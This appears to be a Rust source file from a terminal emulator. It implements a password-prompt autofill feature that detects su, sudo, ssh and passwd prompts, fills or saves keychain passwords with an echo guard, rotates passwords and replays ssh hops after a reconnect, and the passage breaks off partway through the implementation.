//! Miftah in a pane: notices a password prompt at the cursor, looks up the
//! saved password of whoever it asks for (off the UI thread), fills it when
//! Enter is pressed with nothing typed, and after Enter watches the reply:
//! a password typed by hand that worked is offered for saving, a saved one
//! that was refused is offered for forgetting.
//!
//! Where a password is given: what the screen shows is what the far side
//! printed, so it decides nothing alone. A saved password is filled on
//! Enter only in a session where it was saved or used before (see
//! [`miftah::place`]); in any other session the label says so and
//! Shift+Enter allows it there first. After a reconnect only the passwords
//! of the steps being walked are filled, and only commands that are plain
//! switches or were typed here are typed again.
//!
//! The echo guard: a fill sends the first character alone and waits a
//! moment. A real password prompt shows nothing (or a `*`), and the rest
//! follows with Enter; a prompt that shows the character was not a real
//! one, so the character is erased and nothing more is sent.

use std::sync::Arc;
use std::sync::mpsc::{Receiver, Sender, channel};

use wharfterm_core::miftah::{self, Line, Outcome, Passwd, Step, Trail, Who};
use wharfterm_core::secrets::{Secret, SecretKind, SecretStore};
use wharfterm_core::transport::ssh::hop::SshCommand;
use wharfterm_term::Terminal;

/// With `WHARFTERM_DEBUG_MIFTAH=1`, what Miftah sees and decides is written to
/// standard error, to find out why a prompt is not recognised. Never a
/// password: only prompts, commands and decisions.
fn debugging() -> bool {
    static ON: std::sync::OnceLock<bool> = std::sync::OnceLock::new();
    *ON.get_or_init(|| std::env::var_os("WHARFTERM_DEBUG_MIFTAH").is_some_and(|v| v != "0"))
}

macro_rules! trace {
    ($($arg:tt)*) => {
        if debugging() {
            eprintln!("miftah: {}", format!($($arg)*));
        }
    };
}

/// How long a reply is waited for before Miftah stops watching (su takes
/// a few seconds to say no).
const JUDGE_SECONDS: f64 = 15.0;

/// How long the first character of a fill is watched for an echo before
/// the rest is sent. Long enough for the round trip of a slow link.
pub const GUARD_SECONDS: f64 = 0.4;

/// How long `passwd` may take between its prompts and to say how it went.
pub const PASSWD_SECONDS: f64 = 30.0;

/// How long a replayed step may take to reach its prompt after a reconnect.
pub const STEP_SECONDS: f64 = 20.0;

/// Rows above the cursor kept in a [`View`]: enough for a refusal and the
/// prompt that follows it.
const ROWS: u64 = 8;

/// What Miftah needs of a pane's screen, copied out of it.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct View {
    /// The cursor's row counted from the start of the scrollback, so rows
    /// keep their number when the screen scrolls.
    pub cursor_row: u64,
    pub cursor_col: u16,
    /// The cursor's row up to the cursor.
    pub before_cursor: String,
    /// The cursor's whole row.
    pub cursor_line: String,
    /// The rows up to and with the cursor's, oldest first, with their numbers.
    pub rows: Vec<(u64, String)>,
    /// A shell line can be at the cursor: not a full-screen program and not
    /// scrolled back.
    pub usable: bool,
    /// The columns of the screen: a row this long goes on in the next one.
    pub cols: usize,
}

impl View {
    pub fn of(screen: &Terminal) -> View {
        let cursor = screen.cursor();
        let usable = screen.display_offset() == 0 && !screen.modes().alt_screen;
        let history = screen.history_len() as u64;
        let cursor_line = screen.row_text(cursor.row);
        let before_cursor: String = cursor_line.chars().take(usize::from(cursor.col)).collect();
        let first = cursor.row.saturating_sub(ROWS as u16);
        let rows = (first..=cursor.row)
            .map(|row| (history + u64::from(row), screen.row_text(row)))
            .collect();
        View {
            cursor_row: history + u64::from(cursor.row),
            cursor_col: cursor.col,
            before_cursor,
            cursor_line,
            rows,
            usable,
            cols: usize::from(screen.size().0),
        }
    }

    /// The shell line that starts at `row`, with the rows it wraps into, and
    /// the last of those. `None` when the row is no longer near the cursor.
    fn line_at(&self, row: u64) -> Option<(String, u64)> {
        let mut rows = self.rows.iter().skip_while(|(n, _)| *n != row);
        let (first_row, first) = rows.next()?;
        let mut last = *first_row;
        let mut line = first.clone();
        let mut full = first.chars().count() >= self.cols;
        while full && let Some((n, text)) = rows.next() {
            line.push_str(text);
            last = *n;
            full = text.chars().count() >= self.cols;
        }
        Some((line, last))
    }

    /// The text of the rows after `row` up to the cursor's.
    fn after(&self, row: u64) -> String {
        let rows = self.rows.iter().filter(|(n, _)| *n > row).map(|(_, text)| text.as_str());
        rows.collect::<Vec<_>>().join("\n")
    }
}

/// The saved password of the prompt at the cursor, once looked up.
#[derive(Debug, Clone, PartialEq, Eq)]
enum Saved {
    Looking,
    None,
    Some(Secret),
}

/// A password prompt at the cursor.
#[derive(Debug, Clone)]
struct At {
    row: u64,
    who: Who,
    /// A login prompt (`su`, `sudo`, `ssh`) or one of `passwd`'s.
    kind: Kind,
    saved: Saved,
    /// The saved password was used in this session before: Enter fills it.
    here: bool,
    /// A password saved before the current one is still kept.
    previous: bool,
    /// What the user typed at it so far (the prompt does not echo it).
    typed: String,
    /// Esc hid the label.
    hidden: bool,
}

/// Which password prompt.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Kind {
    Login,
    Passwd(Passwd),
}

/// A password being changed with `passwd`: the new one (generated), and
/// how far `passwd` got.
#[derive(Debug, Clone)]
struct Rotation {
    who: Who,
    new: Secret,
    stage: Stage,
    since: f64,
    /// The row of the prompt filled last: until the cursor leaves it, the
    /// prompt there is the one already answered, not a new one.
    answered: Option<u64>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Stage {
    /// The current password went (or was not asked): the new one is next.
    New,
    /// The new one went: typing it again is next.
    Retype,
    /// Typed twice; `passwd`'s verdict is awaited below this row.
    Verdict(u64),
}

/// A password was sent; waiting for the reply.
#[derive(Debug, Clone)]
struct Judging {
    row: u64,
    who: Who,
    since: f64,
    /// Typed by hand (to offer for saving), or `None` when Miftah filled it.
    typed: Option<Secret>,
    /// The password saved before, if any.
    saved: Option<Secret>,
    /// A password saved before that one is still kept.
    previous: bool,
}

/// A fill under way: its first character was sent, the rest waits for the
/// echo guard.
#[derive(Debug, Clone)]
struct Filling {
    row: u64,
    /// The cursor's row up to the cursor when the first character went.
    before: String,
    rest: Secret,
    since: f64,
    who: Who,
    saved: Secret,
    previous: bool,
    /// Whether the reply is judged (a saved password that may be refused);
    /// not for a new one typed into `passwd`, which judges it itself.
    judged: bool,
}

/// The trail being walked again after a reconnect.
#[derive(Debug, Clone)]
struct Replay {
    steps: Vec<Step>,
    /// The step whose prompt is awaited.
    next: usize,
    /// When the awaited step was started; set by the first update.
    since: Option<f64>,
}

/// Something to put to the user after a reply.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Notice {
    /// A password typed by hand worked: save it for this user?
    Save(Who, Secret),
    /// The saved password was refused: forget it?
    Refused(Who),
    /// The saved password was refused, and the one saved before it is
    /// still kept (a change with `passwd` that did not really happen, or a
    /// save over it): put that one back?
    RefusedNew(Who),
    /// The prompt showed the first character of a fill: it was not a real
    /// password prompt, and the rest was not sent.
    Echoed(Who),
    /// Going back to this user after a reconnect stopped, for this reason.
    Stopped(Who, &'static str),
    /// `passwd` took the generated password; it is saved.
    Changed(Who),
    /// Changing the password did not go through; the old one is kept.
    NotChanged(Who, &'static str),
}

/// What an answer to a notice changed in the keychain, for Settings' list.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Change {
    Saved(Who),
    Forgot(Who),
}

/// What the label at the cursor shows.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Label {
    /// The saved password of this user is ready: Enter fills it.
    Ready(String),
    /// At `passwd`'s first prompt, with the current password saved: Enter
    /// fills it, then sets a generated new one.
    Change(String),
    /// At `passwd`'s `New password:`: Enter sets a generated one.
    Generate(String),
    /// A password of this user is saved, but was never used in this
    /// session: Shift+Enter allows it here.
    Elsewhere(String),
}

/// A server the user went on to with `ssh` inside the pane.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Hop {
    /// Who the shell prompt there said they are.
    pub who: Who,
    /// What was typed on the server before.
    pub command: SshCommand,
    /// The password that let them in, when one was asked: typed or filled
    /// in this pane, kept in memory only.
    pub password: Option<Secret>,
}

/// A finished keychain lookup: the key, what was saved under it, whether
/// it was used in the session asked about, and whether the password saved
/// before it is still kept.
type Found = (String, Option<Secret>, bool, bool);

/// Add `place` to the sessions the password of `who` is filled in.
fn allow(store: &dyn SecretStore, who: &Who, place: &str) {
    let key = who.places_key();
    let known = store.get(&key, SecretKind::Password).ok().flatten();
    let mut places: Vec<String> =
        known.iter().flat_map(|known| known.expose().lines()).map(str::to_owned).collect();
    if !places.iter().any(|known| known == place) {
        places.push(place.to_owned());
        let _ = store.set(&key, SecretKind::Password, Secret::new(places.join("\n")));
    }
}

/// Save `new` as the password of `who`, used in `place`. A password saved
/// before is kept beside it until a login with the new one worked: what
/// said the new one is right was text on the screen.
fn save(
    store: &dyn SecretStore,
    who: &Who,
    new: Secret,
    place: &str,
) -> wharfterm_core::Result<()> {
    let old = store.get(&who.key(), SecretKind::Password).ok().flatten();
    if let Some(old) = old.filter(|old| *old != new) {
        let _ = store.set(&who.previous_key(), SecretKind::Password, old);
    }
    store.set(&who.key(), SecretKind::Password, new)?;
    allow(store, who, place);
    Ok(())
}

/// Miftah's state for one pane.
pub struct Watch {
    /// Settings: offer saved passwords at prompts, and offer to save typed ones.
    pub offer: bool,
    pub offer_saving: bool,
    /// Settings: walk the trail again after a reconnect.
    pub restore: bool,
    store: Arc<dyn SecretStore>,
    /// The shell line where Enter was last pressed, away from a prompt.
    ran: Option<Line>,
    /// The row of the shell prompt seen last, until the command typed there
    /// was run and read.
    prompt_row: Option<u64>,
    /// Who the user became in this pane, from the shell prompts seen.
    trail: Trail,
    /// A shell prompt with nothing typed after it is at the cursor.
    at_prompt: bool,
    /// The trail's last step is where the pane is: a shell prompt was seen
    /// since the session was (re)made.
    arrived: bool,
    /// The passwords `ssh` took on the trail, by whom it asked for.
    logins: Vec<(Who, Secret)>,
    /// The session's name (see [`miftah::place`]), as of the last update.
    place: String,
    /// What was typed here since the last Enter, while it is certain: text
    /// alone, nothing recalled or completed by the shell.
    keys: Option<String>,
    /// The command typed here letter by letter before the last Enter.
    typed_line: Option<String>,
    at: Option<At>,
    judging: Option<Judging>,
    filling: Option<Filling>,
    replay: Option<Replay>,
    rotation: Option<Rotation>,
    /// Saves made without a click, for the window to list.
    changes: Vec<Change>,
    pub notice: Option<Notice>,
    /// Shell lines run since the notice came up; it goes after two.
    notice_lines: u8,
    found: (Sender<Found>, Receiver<Found>),
    /// Called when a lookup ends, to draw the label (a repaint).
    wake: Arc<dyn Fn() + Send + Sync>,
    /// The cursor's row last traced, so each change is traced once.
    traced: String,
}

impl Watch {
    pub fn new(store: Arc<dyn SecretStore>, wake: impl Fn() + Send + Sync + 'static) -> Watch {
        Watch {
            offer: true,
            offer_saving: true,
            restore: true,
            store,
            ran: None,
            prompt_row: None,
            trail: Trail::default(),
            at_prompt: false,
            arrived: false,
            logins: Vec::new(),
            place: String::new(),
            keys: Some(String::new()),
            typed_line: None,
            at: None,
            judging: None,
            filling: None,
            replay: None,
            rotation: None,
            changes: Vec::new(),
            notice: None,
            notice_lines: 0,
            found: channel(),
            wake: Arc::new(wake),
            traced: String::new(),
        }
    }

    /// Look at the screen: a prompt appeared or went away, a lookup ended,
    /// a reply came. `session`: who logged in to this pane. Returns bytes
    /// to send to this pane alone: the rest of a fill and Enter, or the
    /// Backspace that erases a first character that showed.
    pub fn update(&mut self, view: &View, session: &Who, now: f64) -> Option<Vec<u8>> {
        if debugging() && view.before_cursor != self.traced {
            self.traced = view.before_cursor.clone();
            trace!(
                "at the cursor {:?} (usable {}): login prompt {:?}, passwd prompt {:?}, \
                 shell prompt {:?}, last command {:?}",
                view.before_cursor,
                view.usable,
                miftah::prompt(&view.before_cursor),
                miftah::passwd_prompt(&view.before_cursor),
                miftah::shell_prompt(&view.before_cursor),
                self.ran.as_ref().map(|ran| (&ran.at, &ran.command)),
            );
        }
        self.place = miftah::place(session);
        while let Ok((key, secret, here, previous)) = self.found.1.try_recv() {
            trace!(
                "keychain {key}: {}, used in this session before: {here}",
                if secret.is_some() { "saved" } else { "nothing saved" }
            );
            if let Some(at) = self.at.as_mut().filter(|at| at.who.key() == key) {
                at.saved = secret.map_or(Saved::None, Saved::Some);
                (at.here, at.previous) = (here, previous);
            }
        }
        if self.filling.is_some() {
            return self.guard(view, now);
        }
        self.read_command(view);
        let here = miftah::shell_prompt(&view.before_cursor).filter(|_| view.usable);
        let before = (self.at_prompt, self.trail.steps().len());
        self.at_prompt = here.is_some();
        if let Some(here) = here {
            // The way there is typed again after a reconnect: only what
            // was typed here, or does nothing but switch (the screen could
            // show any command as the one that was run).
            let typed = self.typed_line.as_deref();
            let via = self.ran.as_ref().map(|ran| ran.command.as_str()).filter(|command| {
                miftah::plain_switch(command) || typed.is_some_and(|typed| typed == *command)
            });
            self.trail.observe(&here, via);
            self.arrived = true;
            self.prompt_row = Some(view.cursor_row);
            if self.trail.steps().len() == 1 {
                self.logins.clear();
            }
        }
        if before != (self.at_prompt, self.trail.steps().len()) {
            // The SFTP panel, drawn before this, follows.
            (self.wake)();
        }
        self.judge(view, now);
        if !self.offer && self.replay.is_none() {
            self.at = None;
            return None;
        }
        // Until the reply moves the cursor, the prompt that was answered is
        // still there: no label for it again.
        if self.judging.as_ref().is_some_and(|judging| judging.row == view.cursor_row) {
            return None;
        }
        self.find_prompt(view, session);
        if self.rotation.is_some() {
            return self.rotation_step(view, now);
        }
        self.replay_step(view, now)
    }

    /// Read the command at the last shell prompt off its own row until the
    /// cursor has left it. At the moment Enter is pressed the screen may not
    /// show all of it yet (the echo is a round trip away), and a pasted
    /// newline or a wrapped line is not seen there at all.
    fn read_command(&mut self, view: &View) {
        let Some(row) = self.prompt_row.filter(|_| view.usable) else { return };
        let Some((text, last)) = view.line_at(row) else { return };
        let line = miftah::line(&text);
        let here = self.trail.steps().last().map(|step| &step.who);
        if line.at.is_some() && line.at.as_ref() == here && !line.command.is_empty() {
            self.ran = Some(line);
        }
        if view.cursor_row > last {
            self.prompt_row = None;
        }
    }

    /// Whether Enter on `text` answers the `ssh` run last (or was pressed
    /// again while it connects): there is no shell prompt on the line.
    fn answers_ssh(&self, text: &str, line: &Line) -> bool {
        let ssh = self.ran.as_ref().is_some_and(|ran| SshCommand::parse(&ran.command).is_some());
        ssh && line.at.is_none() && line.command == text.trim()
    }

    /// Walk the trail again: at the prompt of the step reached, type the
    /// next step's command; at a password prompt on the way, fill the saved
    /// password. Stops (with a notice) when one is missing, refused, or the
    /// prompt does not come in [`STEP_SECONDS`].
    fn replay_step(&mut self, view: &View, now: f64) -> Option<Vec<u8>> {
        let replay = self.replay.as_mut()?;
        let since = *replay.since.get_or_insert(now);
        let here = miftah::shell_prompt(&view.before_cursor).filter(|_| view.usable);
        // The prompt of a later step at the cursor: go on from there (the
        // reconnect may land further along than the first step).
        let further = here.as_ref().and_then(|here| {
            replay.steps.iter().skip(replay.next).position(|step| &step.who == here)
        });
        replay.next += further.unwrap_or(0);
        let awaited = replay.steps.get(replay.next)?.who.clone();
        if here.as_ref() == Some(&awaited) {
            replay.next += 1;
            replay.since = Some(now);
            let Some(step) = replay.steps.get(replay.next).cloned() else {
                self.replay = None;
                return None;
            };
            let Some(via) = step.via else {
                return self.stop(step.who, "the command that got there is not known");
            };
            self.ran = Some(Line { at: Some(awaited), command: via.clone() });
            return Some(format!("{via}\r").into_bytes());
        }
        if now - since > STEP_SECONDS {
            return self.stop(awaited, "its prompt did not come");
        }
        let at = self.at.as_ref()?;
        // Only the password this step asks for, and only where it was used
        // before: a prompt for anyone else's is not answered by itself.
        let wanted = replay.next.checked_sub(1).and_then(|before| {
            let (before, step) = (replay.steps.get(before)?, replay.steps.get(replay.next)?);
            let command = step.via.clone()?;
            let sudo = command.split_whitespace().next() == Some("sudo");
            let line = Line { at: Some(before.who.clone()), command };
            let asked = miftah::whose(&miftah::Prompt::Bare, Some(&line), &before.who);
            Some((asked, sudo.then(|| before.who.clone())))
        });
        let expected = wanted.as_ref().is_some_and(|(asked, sudo)| {
            asked.as_ref() == Some(&at.who) || sudo.as_ref() == Some(&at.who)
        });
        // Before the first step's own prompt there is nothing of the walk yet.
        wanted.as_ref()?;
        if !expected {
            let who = at.who.clone();
            return self.stop(who, "a password was asked that this step does not need");
        }
        match &at.saved {
            Saved::Looking => None,
            Saved::None => self.stop(awaited, "no password is saved for this step"),
            Saved::Some(_) if !at.here => {
                self.stop(awaited, "its password was not used in this session before")
            }
            Saved::Some(_) => {
                let at = self.at.take()?;
                self.fill(at, view, now)
            }
        }
    }

    fn stop(&mut self, who: Who, why: &'static str) -> Option<Vec<u8>> {
        self.replay = None;
        self.notice_lines = 0;
        self.notice = Some(Notice::Stopped(who, why));
        None
    }

    /// The trail is being walked again after a reconnect.
    pub fn restoring(&self) -> bool {
        self.replay.is_some()
    }

    /// The echo guard: send the rest once the first character stayed
    /// hidden for [`GUARD_SECONDS`] (or showed as a mask), stop if it showed.
    fn guard(&mut self, view: &View, now: f64) -> Option<Vec<u8>> {
        let filling = self.filling.as_ref()?;
        let same_row = view.cursor_row == filling.row;
        let shown = match same_row {
            true => view.before_cursor.strip_prefix(&filling.before).map(str::trim_start),
            false => None,
        };
        let masked = shown.is_some_and(|shown| {
            !shown.is_empty() && shown.chars().all(|c| matches!(c, '*' | '•' | '●'))
        });
        let quiet = same_row && shown == Some("");
        if quiet && now - filling.since < GUARD_SECONDS {
            return None;
        }
        let filling = self.filling.take()?;
        if quiet || masked {
            let mut bytes = filling.rest.expose().as_bytes().to_vec();
            bytes.push(b'\r');
            if filling.judged {
                let (row, who, saved) = (filling.row, filling.who, Some(filling.saved));
                let previous = filling.previous;
                self.judging = Some(Judging { row, who, since: now, typed: None, saved, previous });
            }
            return Some(bytes);
        }
        // Offer nothing more at this prompt: it is kept as one with no
        // saved password.
        let (row, who) = (filling.row, filling.who.clone());
        let (saved, typed, kind) = (Saved::None, String::new(), Kind::Login);
        let (here, previous) = (false, false);
        self.at = Some(At { row, who, kind, saved, here, previous, typed, hidden: true });
        self.notice_lines = 0;
        self.notice = Some(Notice::Echoed(filling.who));
        // Take back the character that showed, when it is still on the line.
        shown.filter(|shown| !shown.is_empty()).map(|_| vec![0x7f])
    }

    /// Who the user became in this pane.
    pub fn trail(&self) -> &Trail {
        &self.trail
    }

    /// The pane starts over as a login: for the pictures, where a local
    /// shell is dressed up as a server.
    #[cfg(test)]
    pub fn forget_trail(&mut self) {
        self.trail = Trail::default();
    }

    /// The servers gone on to with `ssh` from the session's own, in order;
    /// `None` while it is not known where the pane is.
    pub fn hops(&self) -> Option<Vec<Hop>> {
        if !self.arrived {
            return None;
        }
        let steps = self.trail.steps().iter();
        let hops = steps.filter_map(|step| {
            let command = SshCommand::parse(step.via.as_deref()?)?;
            let asked = Who::new(step.who.user.clone(), command.host.clone());
            let login = self.logins.iter().find(|(who, _)| *who == asked);
            let password = login.map(|(_, password)| password.clone());
            Some(Hop { who: step.who.clone(), command, password })
        });
        Some(hops.collect())
    }

    /// Whether the shell's directory, as last told, is of the server
    /// [`Watch::hops`] ends at: a prompt is waiting there. Shells whose
    /// prompt says no `user@host` are taken at their word.
    pub fn at_prompt(&self) -> bool {
        self.at_prompt || self.trail.steps().is_empty()
    }

    /// A fill is under way: input waits (it would land in the password).
    pub fn filling(&self) -> bool {
        self.filling.is_some()
    }

    fn find_prompt(&mut self, view: &View, session: &Who) {
        if !view.usable {
            self.at = None;
            return;
        }
        let login = miftah::prompt(&view.before_cursor)
            .and_then(|prompt| miftah::whose(&prompt, self.ran.as_ref(), session))
            .map(|who| (who, Kind::Login));
        let passwd = || {
            let kind = miftah::passwd_prompt(&view.before_cursor)?;
            let who = miftah::passwd_target(self.ran.as_ref()?, session)?;
            Some((who, Kind::Passwd(kind)))
        };
        let Some((who, kind)) = login.or_else(passwd) else {
            self.at = None;
            return;
        };
        let same = |at: &At| at.row == view.cursor_row && at.who == who && at.kind == kind;
        if self.at.as_ref().is_some_and(same) {
            return;
        }
        // Only a login or the current password can be saved already.
        let saved = match kind {
            Kind::Login | Kind::Passwd(Passwd::Current) => {
                self.look_up(&who);
                Saved::Looking
            }
            Kind::Passwd(_) => Saved::None,
        };
        let (row, typed) = (view.cursor_row, String::new());
        let (here, previous) = (false, false);
        self.at = Some(At { row, who, kind, saved, here, previous, typed, hidden: false });
    }

    /// Changing a password with `passwd`: at `New password:` and `Retype
    /// new password:` the generated one is filled; once typed twice,
    /// `passwd`'s answer decides whether it is saved.
    fn rotation_step(&mut self, view: &View, now: f64) -> Option<Vec<u8>> {
        let rotation = self.rotation.as_ref()?;
        let who = rotation.who.clone();
        if now - rotation.since > PASSWD_SECONDS {
            return self.rotation_failed(who, "passwd did not answer");
        }
        if let Stage::Verdict(row) = rotation.stage {
            if view.cursor_row == row {
                // passwd has not replied yet.
                return None;
            }
            let after = view.after(row);
            return match miftah::passwd_outcome(&after, &view.before_cursor)? {
                Outcome::Worked => {
                    let rotation = self.rotation.take()?;
                    let (store, new) = (self.store.clone(), rotation.new);
                    let (whose, place) = (who.clone(), self.place.clone());
                    // The keychain may block: off the UI thread. The old
                    // password is kept until the new one logged in: that
                    // `passwd` took it is only what the screen says.
                    std::thread::spawn(move || {
                        let _ = save(&*store, &whose, new, &place);
                    });
                    self.changes.push(Change::Saved(who.clone()));
                    self.notice_lines = 0;
                    self.notice = Some(Notice::Changed(who));
                    None
                }
                Outcome::Refused => self.rotation_failed(who, "passwd did not take the new one"),
            };
        }
        let here = view.usable.then(|| miftah::shell_prompt(&view.before_cursor)).flatten();
        if here.is_some() {
            return self.rotation_failed(who, "passwd stopped before the new password");
        }
        let at = self.at.as_ref()?;
        if rotation.answered.is_some_and(|row| at.row <= row) {
            // The prompt just filled, still at the cursor until passwd replies.
            return None;
        }
        let next = match (at.kind, rotation.stage) {
            (Kind::Passwd(Passwd::New), Stage::New) => Stage::Retype,
            (Kind::Passwd(Passwd::Retype), Stage::Retype) => Stage::Verdict(at.row),
            (Kind::Passwd(Passwd::New), Stage::Retype) => {
                return self.rotation_failed(who, "passwd did not take the new one");
            }
            _ => return None,
        };
        let at = self.at.take()?;
        let rotation = self.rotation.as_mut()?;
        rotation.stage = next;
        rotation.since = now;
        rotation.answered = Some(at.row);
        let new = Saved::Some(rotation.new.clone());
        self.fill(At { saved: new, ..at }, view, now)
    }

    fn rotation_failed(&mut self, who: Who, why: &'static str) -> Option<Vec<u8>> {
        self.rotation = None;
        self.notice_lines = 0;
        self.notice = Some(Notice::NotChanged(who, why));
        None
    }

    /// Saves and forgets made without a click (a changed password), for
    /// Settings' list.
    pub fn take_changes(&mut self) -> Vec<Change> {
        std::mem::take(&mut self.changes)
    }

    fn look_up(&self, who: &Who) {
        let (store, key, send, wake) =
            (self.store.clone(), who.key(), self.found.0.clone(), self.wake.clone());
        let (places, previous, place) = (who.places_key(), who.previous_key(), self.place.clone());
        // The keychain may block (D-Bus, an unlock dialog).
        trace!("looking up {key} in the keychain");
        std::thread::spawn(move || {
            let secret = match store.get(&key, SecretKind::Password) {
                Ok(secret) => secret,
                Err(e) => {
                    trace!("keychain {key}: {e}");
                    None
                }
            };
            let get = |key: &str| store.get(key, SecretKind::Password).ok().flatten();
            let known = secret.as_ref().and_then(|_| get(&places));
            let here = known.is_some_and(|known| known.expose().lines().any(|l| l == place));
            let previous = secret.is_some() && get(&previous).is_some();
            if send.send((key, secret, here, previous)).is_ok() {
                wake();
            }
        });
    }

    /// Shift+Enter at a password saved for use elsewhere: it may be filled
    /// in this session from now on (Enter then fills it). True if that was
    /// offered (the key is then not sent).
    pub fn confirm(&mut self) -> bool {
        if !matches!(self.label(), Some(Label::Elsewhere(_))) {
            return false;
        }
        let Some(at) = self.at.as_mut() else { return false };
        at.here = true;
        let (store, who, place) = (self.store.clone(), at.who.clone(), self.place.clone());
        std::thread::spawn(move || allow(&*store, &who, &place));
        true
    }

    /// A password prompt is at the cursor: what is typed now is a
    /// password, and goes to this pane alone.
    pub fn at_password(&self) -> bool {
        self.at.is_some()
    }

    fn judge(&mut self, view: &View, now: f64) {
        let Some(judging) = &self.judging else { return };
        if now - judging.since > JUDGE_SECONDS || view.cursor_row < judging.row {
            self.judging = None;
            return;
        }
        if view.cursor_row == judging.row {
            // Still on the prompt that was answered: the server (over SSH,
            // a round trip away) has not replied yet. Not "asked again".
            return;
        }
        let after = view.after(judging.row);
        // After `su`, only the target's own shell prompt means it worked.
        let command = self.ran.as_ref().map(|ran| ran.command.as_str()).unwrap_or_default();
        let su = command.split_whitespace().next() == Some("su");
        let became = su.then(|| judging.who.user.clone());
        let outcome = miftah::outcome(&after, &view.before_cursor, became.as_deref());
        let Some(outcome) = outcome else { return };
        let Some(judging) = self.judging.take() else { return };
        let name = judging.who.name();
        trace!("reply for {name}: {outcome:?} (after {after:?}, became {became:?})");
        let ssh = self.ran.as_ref().is_some_and(|ran| SshCommand::parse(&ran.command).is_some());
        let used = judging.typed.as_ref().or(judging.saved.as_ref());
        if let (Outcome::Worked, true, Some(used)) = (outcome, ssh, used) {
            self.logins.retain(|(who, _)| *who != judging.who);
            self.logins.push((judging.who.clone(), used.clone()));
        }
        if outcome == Outcome::Worked && judging.typed.is_none() && judging.previous {
            // The saved password logged in: the one before it can go.
            let (store, key) = (self.store.clone(), judging.who.previous_key());
            std::thread::spawn(move || {
                let _ = store.delete(&key, SecretKind::Password);
            });
        }
        self.notice_lines = 0;
        self.notice = match (outcome, judging.typed) {
            (Outcome::Worked, Some(typed))
                if self.offer_saving && judging.saved.as_ref() != Some(&typed) =>
            {
                Some(Notice::Save(judging.who, typed))
            }
            (Outcome::Refused, None) if judging.previous => Some(Notice::RefusedNew(judging.who)),
            (Outcome::Refused, None) => Some(Notice::Refused(judging.who)),
            _ => None,
        };
        if outcome == Outcome::Refused && self.replay.is_some() {
            // A refused password ends the walk back; the notice says which.
            self.replay = None;
        }
    }

    /// The label to draw at the cursor, if any.
    pub fn label(&self) -> Option<Label> {
        if self.filling.is_some() {
            return None;
        }
        let at = self.at.as_ref().filter(|at| !at.hidden && at.typed.is_empty())?;
        let saved = matches!(at.saved, Saved::Some(_));
        match at.kind {
            _ if self.rotation.is_some() => None,
            Kind::Login | Kind::Passwd(Passwd::Current) if saved && !at.here => {
                Some(Label::Elsewhere(at.who.label()))
            }
            Kind::Login => saved.then(|| Label::Ready(at.who.label())),
            Kind::Passwd(Passwd::Current) => saved.then(|| Label::Change(at.who.label())),
            Kind::Passwd(Passwd::New) => Some(Label::Generate(at.who.label())),
            Kind::Passwd(Passwd::Retype) => None,
        }
    }

    /// Enter was pressed. When the label offered a password, returns its
    /// first character to send in place of the Enter (the echo guard sends
    /// the rest); a password typed by hand starts watching for the reply.
    pub fn enter(&mut self, view: &View, now: f64) -> Option<Vec<u8>> {
        let typed_line = self.keys.replace(String::new());
        let Some(at) = self.at.take() else {
            if miftah::ssh_question(&view.cursor_line) {
                return None;
            }
            self.typed_line = typed_line.map(|line| line.trim().to_owned());
            let line = miftah::line(&view.cursor_line);
            if !self.answers_ssh(&view.cursor_line, &line) {
                self.ran = Some(line);
            }
            trace!("Enter on {:?}: ran {:?}", view.cursor_line, self.ran);
            if self.notice.is_some() {
                self.notice_lines += 1;
                if self.notice_lines > 2 {
                    self.notice = None;
                }
            }
            return None;
        };
        trace!(
            "Enter at the prompt of {} ({:?}): {} typed, saved {}",
            at.who.name(),
            at.kind,
            at.typed.chars().count(),
            match at.saved {
                Saved::Looking => "still looking",
                Saved::None => "no",
                Saved::Some(_) => "yes",
            },
        );
        let saved = match at.saved {
            Saved::Some(secret) => Some(secret),
            _ => None,
        };
        self.notice = None;
        if !at.typed.is_empty() {
            if at.kind != Kind::Login {
                // Typed by hand into passwd: Miftah keeps out of it.
                return None;
            }
            let typed = Some(Secret::new(at.typed));
            let (row, who, previous) = (at.row, at.who, at.previous);
            self.judging = Some(Judging { row, who, since: now, typed, saved, previous });
            return None;
        }
        // A password never used in this session waits for Shift+Enter.
        if at.hidden || (saved.is_some() && !at.here) {
            return None;
        }
        match at.kind {
            Kind::Login => {}
            Kind::Passwd(Passwd::Retype) => return None,
            Kind::Passwd(stage) => {
                let new = Secret::new(miftah::generate().ok()?);
                let who = at.who.clone();
                if stage == Passwd::New {
                    // No current password asked (root, or not saved): the
                    // new one goes now.
                    let stage = Stage::Retype;
                    let (answered, since) = (Some(at.row), now);
                    let rotation = Rotation { who, new: new.clone(), stage, since, answered };
                    self.rotation = Some(rotation);
                    return self.fill(At { saved: Saved::Some(new), ..at }, view, now);
                }
                let (stage, answered) = (Stage::New, Some(at.row));
                self.rotation = Some(Rotation { who, new, stage, since: now, answered });
            }
        }
        self.fill(At { saved: saved.map_or(Saved::None, Saved::Some), ..at }, view, now)
    }

    /// Start filling the saved password of the prompt `at`: its first
    /// character now, the rest after the echo guard.
    fn fill(&mut self, at: At, view: &View, now: f64) -> Option<Vec<u8>> {
        let Saved::Some(saved) = at.saved else { return None };
        let mut chars = saved.expose().chars();
        let first = chars.next()?.to_string().into_bytes();
        let rest = Secret::new(chars.as_str());
        let before = view.before_cursor.clone();
        let judged = matches!(at.kind, Kind::Login | Kind::Passwd(Passwd::Current));
        let (row, who, previous) = (at.row, at.who, at.previous);
        let filling = Filling { row, before, rest, since: now, who, saved, previous, judged };
        self.filling = Some(filling);
        Some(first)
    }

    /// Text typed or pasted: at a prompt it is (part of) the password,
    /// elsewhere (part of) a command.
    pub fn typed(&mut self, text: &str) {
        match &mut self.at {
            Some(at) => at.typed.push_str(text),
            None => {
                if let Some(keys) = &mut self.keys {
                    keys.push_str(text);
                }
            }
        }
    }

    pub fn backspace(&mut self) {
        match &mut self.at {
            Some(at) => drop(at.typed.pop()),
            None => {
                if let Some(keys) = &mut self.keys {
                    keys.pop();
                }
            }
        }
    }

    /// Ctrl+C or Ctrl+U: what was typed at the prompt is gone.
    pub fn cancel_typed(&mut self) {
        match &mut self.at {
            Some(at) => at.typed.clear(),
            None => self.keys = Some(String::new()),
        }
    }

